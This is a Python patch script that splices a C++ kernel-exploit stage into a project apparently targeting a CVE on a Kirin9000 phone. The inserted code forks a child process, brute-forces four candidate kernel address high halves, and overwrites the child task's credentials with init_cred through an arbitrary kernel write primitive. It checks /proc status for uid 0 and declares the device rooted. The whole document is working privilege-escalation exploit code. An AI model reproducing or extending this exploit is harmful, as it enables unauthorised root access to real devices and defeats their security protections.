#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Proxy L5 v2: the borrowed high half of the linear address can only be
0xffffff80/81/82/83 (12 GiB of RAM), so instead of guessing, try each in turn --
each try costs one cred write and the verification is free (/proc status).
"""
import io

P = r'E:\Kirin9000-43499\ghostlock-app\src\core\session\backend\cve_2026_43499_backend.cpp'
s = io.open(P, encoding='utf-8').read()

A = s.index('            /* Fresh-proxy variant: fork at L5 time')
B = s.index('            uintptr_t l5_store_target =')

NEW = '''            /* Fresh-proxy variant: fork at L5 time so our child is the newest
             * task, i.e. init_task.tasks.prev - 0x538 is exactly it.  The low
             * half of that pointer comes from one read; the high half of a
             * linear address can only be 0xffffff80..83 on a 12 GiB device, so
             * try all four (each try = one cred write, verify is free). */
            if (std::getenv("GLK_L5_PROXY") != nullptr && !l5_oracle) {
                const pid_t px = fork();
                if (px == 0) {
                    for (;;) pause();
                }
                if (px > 0) {
                    const uintptr_t it = ghostlock::profile::slide_init_task();
                    const uint32_t lo = kread32(it + 0x540);
                    pr_info("L5 proxy: pid=%d tail_lo=0x%08x\\n", px, lo);
                    static const uintptr_t his[4] = {
                        0xffffff8200000000ULL, 0xffffff8300000000ULL,
                        0xffffff8000000000ULL, 0xffffff8100000000ULL};
                    for (uint32_t k = 0; k < 4 && lo != 0xffffffffU; k++) {
                        const uintptr_t cand = (his[k] | lo) - 0x538;
                        pr_info("L5 proxy: try hi=0x%016zx task=0x%016zx\\n",
                                static_cast<size_t>(his[k]),
                                static_cast<size_t>(cand));
                        const bool cred_ok2 = l5_write(
                            cand + ghostlock::profile::task_cred_off(),
                            session.addresses.data_alias(
                                session.addresses.init_cred_image_addr()),
                            "L5 proxy: cred=init_cred");
                        if (!cred_ok2) continue;
                        char sp[64];
                        (void) snprintf(sp, sizeof(sp), "/proc/%d/status", px);
                        char buf[1024] = {0};
                        uint32_t uid_now = 0xffffffffU;
                        const int fd = open(sp, O_RDONLY | O_CLOEXEC);
                        if (fd >= 0) {
                            const ssize_t got = read(fd, buf, sizeof(buf) - 1);
                            close(fd);
                            const char *u = (got > 0) ? strstr(buf, "\\nUid:") : nullptr;
                            if (u != nullptr)
                                uid_now = static_cast<uint32_t>(strtoul(u + 5, nullptr, 10));
                        }
                        pr_info("L5 proxy: cred_ok=%d uid_now=%u\\n",
                                static_cast<int>(cred_ok2), uid_now);
                        if (uid_now == 0) {
                            pr_success("L5 proxy: CHILD IS uid 0 AND ALIVE\\n");
                            (void) l5_write(cand + ghostlock::profile::task_pid_off(),
                                            static_cast<uintptr_t>(0xffffff8000000000ULL),
                                            "L5 proxy: pid0");
                            chain.ever_rooted = 1;
                            return VictimRound::Rooted;
                        }
                    }
                }
            }

'''
s = s[:A] + NEW + s[B:]
io.open(P, 'w', encoding='utf-8', newline='\n').write(s)
print('proxy v2 (4 high-half candidates)')
